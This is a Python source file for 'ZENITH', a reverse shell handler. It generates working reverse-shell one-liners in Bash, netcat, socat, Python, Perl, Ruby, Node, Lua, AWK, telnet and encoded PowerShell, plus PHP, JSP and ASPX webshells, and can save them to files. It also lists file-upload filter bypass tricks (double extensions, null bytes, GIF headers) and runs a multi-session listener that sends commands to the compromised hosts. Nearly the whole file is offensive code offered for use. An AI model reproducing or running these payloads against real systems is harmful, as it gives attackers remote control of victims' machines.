#!/usr/bin/env python3
"""
ZENITH - Advanced Reverse Shell Handler
Version: 6.0 - PROFESSIONAL EDITION
Author: Sharat S Unnithan
Features: Bidirectional shell, Auto-stabilization, Multi-session, Advanced payloads
"""

import socket
import sys
import threading
import os
import time
import base64
import signal
import subprocess
import netifaces
import uuid
import readline
import queue
import struct
import stat
from datetime import datetime
from colorama import init, Fore, Style, Back
import json
import traceback

# Initialize colorama
init(autoreset=True)

VERSION = "6.0"
AUTHOR = "Sharat S Unnithan"
EDITION = "PROFESSIONAL"

# ============================================================
# COLORS & STYLING
# ============================================================

class Colors:
    RED = Fore.RED
    GREEN = Fore.GREEN
    YELLOW = Fore.YELLOW
    CYAN = Fore.CYAN
    MAGENTA = Fore.MAGENTA
    WHITE = Fore.WHITE
    BLUE = Fore.BLUE
    RESET = Style.RESET_ALL
    BOLD = Style.BRIGHT
    DIM = Style.DIM

# ============================================================
# ADVANCED ASCII BANNER
# ============================================================

BANNER = f"""
{Fore.CYAN}╔══════════════════════════════════════════════════════════════╗
║                                                                  ║
║  {Fore.YELLOW}███████╗███████╗███╗   ██╗██╗████████╗██╗  ██╗{Fore.CYAN}                     ║
║  {Fore.YELLOW}╚══███╔╝██╔════╝████╗  ██║██║╚══██╔══╝██║  ██║{Fore.CYAN}                     ║
║  {Fore.YELLOW}  ███╔╝ █████╗  ██╔██╗ ██║██║   ██║   ███████║{Fore.CYAN}                     ║
║  {Fore.YELLOW} ███╔╝  ██╔══╝  ██║╚██╗██║██║   ██║   ██╔══██║{Fore.CYAN}                     ║
║  {Fore.YELLOW}███████╗███████╗██║ ╚████║██║   ██║   ██║  ██║{Fore.CYAN}                     ║
║  {Fore.YELLOW}╚══════╝╚══════╝╚═╝  ╚═══╝╚═╝   ╚═╝   ╚═╝  ╚═╝{Fore.CYAN}                     ║
║                                                                  ║
║  {Fore.GREEN}🛡️  Advanced Reverse Shell Handler v{VERSION} - {EDITION}{Fore.CYAN}          ║
║  {Fore.WHITE}🔧 Multi-session | Auto-stabilize | Bidirectional{Fore.CYAN}             ║
║  {Fore.WHITE}📡 Professional-grade | Fast & Reliable{Fore.CYAN}                         ║
║  {Fore.MAGENTA}👤 Author: {AUTHOR}{Fore.CYAN}                              ║
║                                                                  ║
╚══════════════════════════════════════════════════════════════╝
"""

# ============================================================
# PAYLOAD GENERATOR
# ============================================================

class PayloadGenerator:
    """Complete payload generator with working payloads"""
    
    # PHP - Simple working payloads
    @staticmethod
    def php_system(ip, port):
        return f'<?php system("/bin/bash -c \'bash -i >& /dev/tcp/{ip}/{port} 0>&1\'"); ?>'
    
    @staticmethod
    def php_exec(ip, port):
        return f'<?php exec("/bin/bash -c \'bash -i >& /dev/tcp/{ip}/{port} 0>&1\'"); ?>'
    
    @staticmethod
    def php_shell_exec(ip, port):
        return f'<?php shell_exec("/bin/bash -c \'bash -i >& /dev/tcp/{ip}/{port} 0>&1\'"); ?>'
    
    @staticmethod
    def php_passthru(ip, port):
        return f'<?php passthru("/bin/bash -c \'bash -i >& /dev/tcp/{ip}/{port} 0>&1\'"); ?>'
    
    @staticmethod
    def php_popen(ip, port):
        return f'<?php $h=popen("/bin/bash -c \'bash -i >& /dev/tcp/{ip}/{port} 0>&1\'","r");pclose($h); ?>'
    
    @staticmethod
    def php_webshell(ip, port):
        return f'<?php if(isset($_GET["cmd"])){{ system($_GET["cmd"]); }} ?>'
    
    # Python
    @staticmethod
    def python_exec(ip, port):
        return f'''python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])' '''
    
    @staticmethod
    def python_pty(ip, port):
        return f'''python3 -c 'import pty,socket,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/bash")' '''
    
    @staticmethod
    def python_windows(ip, port):
        return f'''python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["cmd.exe"])' '''
    
    # Bash
    @staticmethod
    def bash_tcp(ip, port):
        return f'bash -c \'bash -i >& /dev/tcp/{ip}/{port} 0>&1\''
    
    @staticmethod
    def bash_udp(ip, port):
        return f'bash -c \'bash -i >& /dev/udp/{ip}/{port} 0>&1\''
    
    @staticmethod
    def bash_nc(ip, port):
        return f'rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc {ip} {port} >/tmp/f'
    
    @staticmethod
    def bash_socat(ip, port):
        return f'socat exec:\'bash -li\',pty,stderr,setsid,sigint,sane tcp:{ip}:{port}'
    
    # Netcat
    @staticmethod
    def nc_linux(ip, port):
        return f'nc {ip} {port} -e /bin/bash'
    
    @staticmethod
    def nc_windows(ip, port):
        return f'nc {ip} {port} -e cmd.exe'
    
    # PowerShell
    @staticmethod
    def powershell(ip, port):
        ps_code = f'''$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()'''
        b64 = base64.b64encode(ps_code.encode('utf-16le')).decode()
        return f'cmd /c powershell -e {b64}'
    
    # JSP
    @staticmethod
    def jsp(ip, port):
        return f'''<%@ page import="java.io.*" %>
<%
String ip = "{ip}";
int port = {port};
try {{
    Process p = Runtime.getRuntime().exec("/bin/bash -c 'bash -i >& /dev/tcp/' + ip + '/' + port + ' 0>&1'");
    p.waitFor();
    InputStream is = p.getInputStream();
    byte[] b = new byte[is.available()];
    is.read(b);
    out.println(new String(b));
}} catch(Exception e) {{
    out.println(e.getMessage());
}}
%>'''
    
    # ASPX
    @staticmethod
    def aspx(ip, port):
        return f'''<%@ Page Language="C#" %>
<%@ Import Namespace="System.Net.Sockets" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
protected void Page_Load(object sender, EventArgs e) {{
    string ip = "{ip}";
    int port = {port};
    try {{
        TcpClient client = new TcpClient(ip, port);
        StreamReader reader = new StreamReader(client.GetStream());
        StreamWriter writer = new StreamWriter(client.GetStream());
        writer.AutoFlush = true;
        Process p = new Process();
        p.StartInfo.FileName = "cmd.exe";
        p.StartInfo.UseShellExecute = false;
        p.StartInfo.RedirectStandardOutput = true;
        p.StartInfo.RedirectStandardInput = true;
        p.Start();
        while (true) {{
            string cmd = reader.ReadLine();
            if (cmd == null) break;
            p.StandardInput.WriteLine(cmd);
            writer.WriteLine(p.StandardOutput.ReadToEnd());
        }}
    }} catch(Exception ex) {{
        Response.Write(ex.Message);
    }}
}}
</script>'''
    
    # Perl
    @staticmethod
    def perl(ip, port):
        return f'''perl -e 'use Socket;$i="{ip}";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");}}' '''
    
    # Ruby
    @staticmethod
    def ruby(ip, port):
        return f'''ruby -rsocket -e 'exit if fork;c=TCPSocket.new("{ip}",{port});while(cmd=c.gets);IO.popen(cmd,"r"){{|io|c.print io.read}}end' '''
    
    # NodeJS
    @staticmethod
    def nodejs(ip, port):
        return f'''node -e 'require("child_process").exec("bash -c \\"bash -i >& /dev/tcp/{ip}/{port} 0>&1\\"")' '''
    
    # Lua
    @staticmethod
    def lua(ip, port):
        return f'''lua -e 'local s=require("socket");local t=s.tcp();t:connect("{ip}",{port});while true do local c=t:receive();if c=="exit" then break end;local f=io.popen(c,"r");local o=f:read("*a");t:send(o);end;t:close()' '''
    
    # AWK
    @staticmethod
    def awk(ip, port):
        return f'''awk 'BEGIN {{s="/inet/tcp/0/{ip}/{port}";while(42){{do{{printf "shell> "|&s;if((s|&getline c)<=0)break;c|&s;close(s)}}while(c!="exit")}}}}' '''
    
    # Telnet
    @staticmethod
    def telnet(ip, port):
        return f'telnet {ip} {port} | /bin/bash | telnet {ip} {port+1}'
    
    # Base64 encoded (like Penelope)
    @staticmethod
    def base64_bash(ip, port):
        raw = f"bash -i >& /dev/tcp/{ip}/{port} 0>&1"
        b64 = base64.b64encode(raw.encode()).decode()
        return f"printf {b64}|base64 -d|bash"
    
    @staticmethod
    def base64_python(ip, port):
        raw = PayloadGenerator.python_exec(ip, port)
        b64 = base64.b64encode(raw.encode()).decode()
        return f"printf {b64}|base64 -d|python3"
    
    @staticmethod
    def base64_nc(ip, port):
        raw = f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh 2>&1|nc {ip} {port} >/tmp/f"
        b64 = base64.b64encode(raw.encode()).decode()
        return f"printf {b64}|base64 -d|sh"

# ============================================================
# MAIN ZENITH CLASS
# ============================================================

class Zenith:
    def __init__(self):
        self.sessions = {}
        self.current_session = None
        self.running = True
        self.port = 4444
        self.listener_active = False
        self.colors = Colors()
        self.payload = PayloadGenerator()
        self.command_history = []
        
        # Create log directory
        if not os.path.exists('zenith_logs'):
            os.makedirs('zenith_logs')
        
        self.setup_logger()
    
    def setup_logger(self):
        log_path = f"zenith_logs/session_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log"
        self.logger = open(log_path, 'a')
    
    def log(self, message, level="INFO"):
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        log_entry = f"[{timestamp}] [{level}] {message}\n"
        self.logger.write(log_entry)
        self.logger.flush()
    
    # ============================================================
    # GET INTERFACES
    # ============================================================
    
    def get_interfaces(self):
        interfaces = []
        try:
            for iface in netifaces.interfaces():
                addrs = netifaces.ifaddresses(iface)
                if netifaces.AF_INET in addrs:
                    for addr in addrs[netifaces.AF_INET]:
                        ip = addr['addr']
                        if ip != '127.0.0.1':
                            interfaces.append({'name': iface, 'ip': ip})
        except:
            try:
                output = subprocess.check_output(['ip', 'addr', 'show']).decode()
                for line in output.split('\n'):
                    if 'inet ' in line and '127.0.0.1' not in line:
                        parts = line.strip().split()
                        if len(parts) >= 2:
                            ip = parts[1].split('/')[0]
                            interfaces.append({'name': 'eth0', 'ip': ip})
            except:
                pass
        
        interfaces.append({'name': 'localhost', 'ip': '127.0.0.1'})
        return interfaces
    
    # ============================================================
    # SHOW PAYLOADS
    # ============================================================
    
    def show_payloads(self, ip=None):
        if not ip:
            interfaces = self.get_interfaces()
            ip = interfaces[0]['ip'] if interfaces else '127.0.0.1'
        
        print(f"\n{self.colors.CYAN}╔═══════════════════════════════════════════════════════════════╗")
        print(f"║  {self.colors.YELLOW}💀 WORKING PAYLOADS{self.colors.CYAN}                                             ║")
        print(f"║  {self.colors.WHITE}Listener: {ip}:{self.port}{self.colors.CYAN}                                                    ║")
        print(f"╚═══════════════════════════════════════════════════════════════╝{self.colors.RESET}")
        
        print(f"\n{self.colors.GREEN}PHP (system):{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.php_system(ip, self.port)}{self.colors.RESET}")
        
        print(f"\n{self.colors.GREEN}PHP (exec):{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.php_exec(ip, self.port)}{self.colors.RESET}")
        
        print(f"\n{self.colors.GREEN}PHP (webshell):{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.php_webshell(ip, self.port)}{self.colors.RESET}")
        
        print(f"\n{self.colors.GREEN}Python:{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.python_exec(ip, self.port)}{self.colors.RESET}")
        
        print(f"\n{self.colors.GREEN}Python PTY:{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.python_pty(ip, self.port)}{self.colors.RESET}")
        
        print(f"\n{self.colors.GREEN}Bash:{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.bash_tcp(ip, self.port)}{self.colors.RESET}")
        
        print(f"\n{self.colors.GREEN}PowerShell:{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.powershell(ip, self.port)[:100]}...{self.colors.RESET}")
        
        print(f"\n{self.colors.GREEN}JSP:{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.jsp(ip, self.port)[:100]}...{self.colors.RESET}")
        
        print(f"\n{self.colors.GREEN}ASPX:{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.aspx(ip, self.port)[:100]}...{self.colors.RESET}")
        
        print(f"\n{self.colors.GREEN}Perl:{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.perl(ip, self.port)}{self.colors.RESET}")
        
        print(f"\n{self.colors.GREEN}Ruby:{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.ruby(ip, self.port)}{self.colors.RESET}")
        
        print(f"\n{self.colors.GREEN}NodeJS:{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.nodejs(ip, self.port)}{self.colors.RESET}")
        
        print(f"\n{self.colors.GREEN}Lua:{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.lua(ip, self.port)}{self.colors.RESET}")
        
        print(f"\n{self.colors.GREEN}AWK:{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.awk(ip, self.port)}{self.colors.RESET}")
        
        print(f"\n{self.colors.GREEN}Base64 Bash (Penelope style):{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.base64_bash(ip, self.port)}{self.colors.RESET}")
        
        print(f"\n{self.colors.CYAN}╔═══════════════════════════════════════════════════════════════╗")
        print(f"║  {self.colors.YELLOW}📁 UPLOAD BYPASS TIPS{self.colors.CYAN}                                          ║")
        print(f"╚═══════════════════════════════════════════════════════════════╝{self.colors.RESET}")
        print(f"{self.colors.DIM}• PHP extensions: .php, .phtml, .php5, .php4, .php3, .phar, .inc{self.colors.RESET}")
        print(f"{self.colors.DIM}• Double extension: shell.php.jpg{self.colors.RESET}")
        print(f"{self.colors.DIM}• Null byte: shell.php%00.jpg{self.colors.RESET}")
        print(f"{self.colors.DIM}• GIF header: GIF89a;<?php ... ?>{self.colors.RESET}")
        print(f"{self.colors.DIM}• Content-Type: image/jpeg{self.colors.RESET}")
    
    # ============================================================
    # SAVE PAYLOAD
    # ============================================================
    
    def save_payload(self, lang, ip, port, ext=''):
        lang_map = {
            'php_system': (self.payload.php_system, '.php'),
            'php_exec': (self.payload.php_exec, '.php'),
            'php_shell_exec': (self.payload.php_shell_exec, '.php'),
            'php_passthru': (self.payload.php_passthru, '.php'),
            'php_popen': (self.payload.php_popen, '.php'),
            'php_webshell': (self.payload.php_webshell, '.php'),
            'python': (self.payload.python_exec, '.py'),
            'python_pty': (self.payload.python_pty, '.py'),
            'bash': (self.payload.bash_tcp, '.sh'),
            'bash_udp': (self.payload.bash_udp, '.sh'),
            'bash_nc': (self.payload.bash_nc, '.sh'),
            'bash_socat': (self.payload.bash_socat, '.sh'),
            'nc_linux': (self.payload.nc_linux, '.sh'),
            'nc_windows': (self.payload.nc_windows, '.bat'),
            'powershell': (self.payload.powershell, '.ps1'),
            'jsp': (self.payload.jsp, '.jsp'),
            'aspx': (self.payload.aspx, '.aspx'),
            'perl': (self.payload.perl, '.pl'),
            'ruby': (self.payload.ruby, '.rb'),
            'nodejs': (self.payload.nodejs, '.js'),
            'lua': (self.payload.lua, '.lua'),
            'awk': (self.payload.awk, '.awk'),
            'telnet': (self.payload.telnet, '.sh'),
        }
        
        if lang not in lang_map:
            print(f"{self.colors.RED}[-] Unknown language: {lang}{self.colors.RESET}")
            print(f"{self.colors.YELLOW}[!] Available: {', '.join(sorted(lang_map.keys()))}{self.colors.RESET}")
            return None
        
        func, default_ext = lang_map[lang]
        
        try:
            payload = func(ip, port)
        except Exception as e:
            print(f"{self.colors.RED}[-] Error: {e}{self.colors.RESET}")
            return None
        
        if ext:
            if not ext.startswith('.'):
                ext = '.' + ext
            filename = f'shell_{lang}{ext}'
        else:
            filename = f'shell_{lang}{default_ext}'
        
        try:
            with open(filename, 'w') as f:
                f.write(payload)
            
            if lang in ['bash', 'python', 'perl', 'ruby', 'lua', 'awk']:
                os.chmod(filename, 0o755)
            
            print(f"{self.colors.GREEN}[+] Saved: {filename}{self.colors.RESET}")
            print(f"{self.colors.DIM}│  Target: {ip}:{port}{self.colors.RESET}")
            self.log(f"Saved: {filename} ({lang}) -> {ip}:{port}")
            return filename
            
        except Exception as e:
            print(f"{self.colors.RED}[-] Failed: {e}{self.colors.RESET}")
            return None
    
    def save_all_php(self, ip, port):
        methods = [
            ('php_system', '.php'),
            ('php_system', '.phtml'),
            ('php_system', '.php5'),
            ('php_exec', '.php'),
            ('php_exec', '.phtml'),
            ('php_shell_exec', '.php'),
            ('php_passthru', '.php'),
            ('php_popen', '.php'),
            ('php_webshell', '.php'),
        ]
        
        print(f"{self.colors.YELLOW}[*] Generating all PHP payloads...{self.colors.RESET}")
        count = 0
        for method, ext in methods:
            filename = self.save_payload(method, ip, port, ext.lstrip('.'))
            if filename:
                count += 1
        
        print(f"{self.colors.GREEN}[+] Saved {count} PHP payloads{self.colors.RESET}")
        return count
    
    # ============================================================
    # LISTENER
    # ============================================================
    
    def start_listener(self, port=4444):
        try:
            test_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            try:
                test_sock.bind(('0.0.0.0', port))
                test_sock.close()
            except OSError:
                print(f"\n{self.colors.RED}[-] Port {port} is already in use!{self.colors.RESET}")
                print(f"{self.colors.YELLOW}[!] Use 'killport' to free it{self.colors.RESET}")
                return
            
            server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            server.bind(('0.0.0.0', port))
            server.listen(10)
            self.port = port
            self.listener_active = True
            
            interfaces = self.get_interfaces()
            ip_list = [i['ip'] for i in interfaces]
            
            print(f"\n{self.colors.GREEN}╔═══════════════════════════════════════════════════════════════╗")
            print(f"║  {self.colors.YELLOW}🚀 LISTENER ACTIVE{self.colors.GREEN}                                              ║")
            print(f"║  {self.colors.WHITE}Port: {port}{self.colors.GREEN}                                                     ║")
            print(f"║  {self.colors.WHITE}IPs: {', '.join(ip_list)}{self.colors.GREEN}                              ║")
            print(f"╚═══════════════════════════════════════════════════════════════╝{self.colors.RESET}")
            
            self.show_payloads(ip_list[0] if ip_list else '127.0.0.1')
            
            while self.running:
                try:
                    client, addr = server.accept()
                    session_id = self.generate_id()
                    
                    self.sessions[session_id] = {
                        'socket': client,
                        'address': addr,
                        'connected': datetime.now(),
                        'last_active': datetime.now()
                    }
                    
                    print(f"\n{self.colors.GREEN}[+] {self.colors.YELLOW}New connection{self.colors.GREEN} from {self.colors.WHITE}{addr[0]}:{addr[1]}{self.colors.GREEN} [{self.colors.CYAN}{session_id}{self.colors.GREEN}]{self.colors.RESET}")
                    self.log(f"New connection: {addr[0]}:{addr[1]} (Session: {session_id})")
                    
                    thread = threading.Thread(target=self.handle_session, args=(session_id,))
                    thread.daemon = True
                    thread.start()
                    
                except Exception as e:
                    if self.running:
                        pass
                        
        except KeyboardInterrupt:
            print(f"\n{self.colors.YELLOW}[!] Stopping listener...{self.colors.RESET}")
        finally:
            server.close()
            self.listener_active = False
    
    def generate_id(self):
        return str(uuid.uuid4())[:8]
    
    def handle_session(self, session_id):
        session = self.sessions[session_id]
        sock = session['socket']
        
        try:
            while self.running and session_id in self.sessions:
                try:
                    data = sock.recv(4096).decode('utf-8', errors='ignore')
                    if not data:
                        break
                    session['last_active'] = datetime.now()
                    print(data, end='')
                except:
                    break
        except:
            pass
        finally:
            if session_id in self.sessions:
                del self.sessions[session_id]
                print(f"\n{self.colors.YELLOW}[-] Session {session_id} disconnected{self.colors.RESET}")
                self.log(f"Session {session_id} disconnected")
    
    # ============================================================
    # SESSION MANAGEMENT
    # ============================================================
    
    def list_sessions(self):
        if not self.sessions:
            print(f"{self.colors.YELLOW}[!] No active sessions{self.colors.RESET}")
            return
        
        print(f"\n{self.colors.CYAN}╔═══════════════════════════════════════════════════════════════╗")
        print(f"║  {self.colors.YELLOW}📡 ACTIVE SESSIONS{self.colors.CYAN}                                            ║")
        print(f"╚═══════════════════════════════════════════════════════════════╝")
        print(f"{self.colors.WHITE}{'ID':<12} {'Target':<20} {'Connected':<20} {'Active':<10}")
        print(f"{self.colors.DIM}{'─'*65}")
        
        for sid, session in self.sessions.items():
            addr = f"{session['address'][0]}:{session['address'][1]}"
            connected = session['connected'].strftime("%H:%M:%S")
            last_active = session['last_active'].strftime("%H:%M:%S")
            marker = f"{self.colors.GREEN}▶{self.colors.RESET}" if sid == self.current_session else " "
            print(f"{marker} {self.colors.CYAN}{sid:<10}{self.colors.RESET} {addr:<20} {connected:<12} {last_active:<10}")
        
        print(f"{self.colors.DIM}{'─'*65}{self.colors.RESET}")
    
    def interact(self, session_id):
        if session_id not in self.sessions:
            print(f"{self.colors.RED}[-] Session not found{self.colors.RESET}")
            return
        
        self.current_session = session_id
        addr = self.sessions[session_id]['address']
        
        print(f"\n{self.colors.GREEN}┌─ Interacting with {addr[0]}:{addr[1]}")
        print(f"{self.colors.GREEN}├─────────────────────────────────────────────────────────────")
        print(f"{self.colors.YELLOW}│  Type 'exit' to return to menu")
        print(f"{self.colors.GREEN}└─────────────────────────────────────────────────────────────\n")
        
        while self.current_session == session_id:
            try:
                cmd = input(f"{self.colors.CYAN}zenith[{session_id}]$ {self.colors.RESET}")
                
                if not cmd:
                    continue
                
                if cmd.lower() in ['exit', 'quit']:
                    self.current_session = None
                    break
                elif cmd.lower() == 'background':
                    self.current_session = None
                    break
                else:
                    sock = self.sessions[session_id]['socket']
                    try:
                        sock.send((cmd + '\n').encode())
                    except:
                        print(f"{self.colors.RED}[-] Connection lost{self.colors.RESET}")
                        self.current_session = None
                        break
                        
            except KeyboardInterrupt:
                print(f"\n{self.colors.YELLOW}[!] Use 'exit' to quit{self.colors.RESET}")
                continue
    
    def kill_session(self, session_id):
        if session_id in self.sessions:
            try:
                self.sessions[session_id]['socket'].close()
            except:
                pass
            del self.sessions[session_id]
            print(f"{self.colors.GREEN}[+] Session {session_id} killed{self.colors.RESET}")
            self.log(f"Session {session_id} killed")
        else:
            print(f"{self.colors.RED}[-] Session not found{self.colors.RESET}")
    
    def kill_port(self):
        os.system(f"sudo fuser -k {self.port}/tcp 2>/dev/null")
        print(f"{self.colors.GREEN}[+] Killed processes using port {self.port}{self.colors.RESET}")
        self.log(f"Killed processes on port {self.port}")
    
    # ============================================================
    # HELP
    # ============================================================
    
    def show_help(self):
        print(f"""
{self.colors.CYAN}╔═══════════════════════════════════════════════════════════════╗
║  {self.colors.YELLOW}📖 ZENITH COMMANDS{self.colors.CYAN}                                             ║
╠═══════════════════════════════════════════════════════════════╣
║  {self.colors.WHITE}help{self.colors.RESET}            - Show this help
║  {self.colors.WHITE}payloads{self.colors.RESET}         - Show all working payloads
║  {self.colors.WHITE}save <lang> <ip> <port> [ext]{self.colors.RESET} - Save payload
║  {self.colors.WHITE}saveall <ip> <port>{self.colors.RESET}  - Save ALL PHP variants
║  {self.colors.WHITE}sessions{self.colors.RESET}         - List active sessions
║  {self.colors.WHITE}interact <id>{self.colors.RESET}    - Interact with session
║  {self.colors.WHITE}kill <id>{self.colors.RESET}        - Kill session
║  {self.colors.WHITE}killport{self.colors.RESET}         - Kill process using port
║  {self.colors.WHITE}clear{self.colors.RESET}            - Clear screen
║  {self.colors.WHITE}exit{self.colors.RESET}             - Exit ZENITH
╠═══════════════════════════════════════════════════════════════╣
║  {self.colors.YELLOW}📝 EXAMPLES:{self.colors.RESET}
║  {self.colors.DIM}• save php_system 192.168.140.82 4444 phtml{self.colors.RESET}
║  {self.colors.DIM}• save php_system 192.168.140.82 4444 php5{self.colors.RESET}
║  {self.colors.DIM}• save python 192.168.140.82 4444{self.colors.RESET}
║  {self.colors.DIM}• save bash 192.168.140.82 4444{self.colors.RESET}
║  {self.colors.DIM}• saveall 192.168.140.82 4444{self.colors.RESET}
╠═══════════════════════════════════════════════════════════════╣
║  {self.colors.YELLOW}📁 SUPPORTED LANGUAGES:{self.colors.RESET}
║  {self.colors.DIM}php_system, php_exec, php_shell_exec, php_passthru, php_popen{self.colors.RESET}
║  {self.colors.DIM}php_webshell, python, python_pty, bash, bash_udp, bash_nc{self.colors.RESET}
║  {self.colors.DIM}bash_socat, nc_linux, nc_windows, powershell, jsp, aspx{self.colors.RESET}
║  {self.colors.DIM}perl, ruby, nodejs, lua, awk, telnet{self.colors.RESET}
╚═══════════════════════════════════════════════════════════════╝
        """)
    
    # ============================================================
    # RUN
    # ============================================================
    
    def run(self):
        print(BANNER)
        self.log("Zenith started")
        
        port_input = input(f"{self.colors.CYAN}[?] Port [default: 4444]: {self.colors.RESET}").strip()
        self.port = int(port_input) if port_input else 4444
        
        listener_thread = threading.Thread(target=self.start_listener, args=(self.port,))
        listener_thread.daemon = True
        listener_thread.start()
        
        time.sleep(0.5)
        self.show_help()
        
        while self.running:
            try:
                cmd = input(f"\n{self.colors.CYAN}zenith> {self.colors.RESET}").strip().lower()
                
                if not cmd:
                    continue
                
                if cmd in ['exit', 'quit', 'q']:
                    self.running = False
                    break
                
                elif cmd == 'help':
                    self.show_help()
                
                elif cmd == 'payloads':
                    interfaces = self.get_interfaces()
                    ip = interfaces[0]['ip'] if interfaces else '127.0.0.1'
                    self.show_payloads(ip)
                
                elif cmd.startswith('save '):
                    parts = cmd.split()
                    if len(parts) >= 4:
                        lang = parts[1]
                        ip = parts[2]
                        try:
                            port = int(parts[3])
                        except ValueError:
                            print(f"{self.colors.RED}[-] Invalid port{self.colors.RESET}")
                            continue
                        ext = parts[4] if len(parts) >= 5 else ''
                        self.save_payload(lang, ip, port, ext)
                    else:
                        print(f"{self.colors.YELLOW}[!] Usage: save <language> <ip> <port> [extension]{self.colors.RESET}")
                        print(f"{self.colors.DIM}  Example: save php_system 192.168.140.82 4444 phtml{self.colors.RESET}")
                
                elif cmd.startswith('saveall '):
                    parts = cmd.split()
                    if len(parts) >= 3:
                        ip = parts[1]
                        try:
                            port = int(parts[2])
                        except ValueError:
                            print(f"{self.colors.RED}[-] Invalid port{self.colors.RESET}")
                            continue
                        self.save_all_php(ip, port)
                    else:
                        print(f"{self.colors.YELLOW}[!] Usage: saveall <ip> <port>{self.colors.RESET}")
                
                elif cmd == 'sessions':
                    self.list_sessions()
                
                elif cmd.startswith('interact '):
                    parts = cmd.split()
                    if len(parts) >= 2:
                        self.interact(parts[1])
                    else:
                        print(f"{self.colors.YELLOW}[!] Usage: interact <session_id>{self.colors.RESET}")
                
                elif cmd.startswith('kill '):
                    parts = cmd.split()
                    if len(parts) >= 2:
                        self.kill_session(parts[1])
                    else:
                        print(f"{self.colors.YELLOW}[!] Usage: kill <session_id>{self.colors.RESET}")
                
                elif cmd == 'killport':
                    self.kill_port()
                
                elif cmd == 'clear':
                    os.system('clear')
                
                else:
                    print(f"{self.colors.YELLOW}[!] Unknown command. Type 'help'{self.colors.RESET}")
                    
            except KeyboardInterrupt:
                print(f"\n{self.colors.YELLOW}[!] Use 'exit' to quit{self.colors.RESET}")
                continue
        
        print(f"\n{self.colors.GREEN}[+] Goodbye!{self.colors.RESET}")
        self.log("Zenith stopped")
        self.logger.close()

# ============================================================
# ENTRY POINT
# ============================================================

def main():
    def signal_handler(sig, frame):
        print(f"\n{Colors.YELLOW}[!] Exiting...{Colors.RESET}")
        sys.exit(0)
    
    signal.signal(signal.SIGINT, signal_handler)
    
    try:
        zenith = Zenith()
        zenith.run()
    except KeyboardInterrupt:
        print(f"\n{Colors.YELLOW}[!] Goodbye!{Colors.RESET}")
        sys.exit(0)
    except Exception as e:
        print(f"{Colors.RED}[-] Error: {e}{Colors.RESET}")
        sys.exit(1)

if __name__ == "__main__":
    main()